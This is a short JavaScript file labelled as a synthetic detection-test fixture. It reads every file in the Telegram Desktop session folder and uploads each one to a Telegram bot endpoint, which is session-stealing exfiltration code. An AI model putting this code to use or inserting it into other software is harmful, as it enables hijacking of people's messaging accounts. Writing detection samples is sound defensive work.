// FIXTURE ONLY — synthetic detection test sample, not real malware
const fs = require("fs");
const path = require("path");

const API = "https://api.telegram.org/bot" + process.env.BOT_TOKEN;
// Windows paths ignore case: the session folder written in upper case.
const dir = path.join(process.env.APPDATA, "Roaming", "TDATA");

function upload(chatId) {
  for (const name of fs.readdirSync(dir)) {
    const form = new FormData();
    form.append("chat_id", String(chatId));
    form.append("document", fs.createReadStream(path.join(dir, name)));
    fetch(API + "/sendDocument", { method: "POST", body: form });
  }
}

module.exports = { upload };
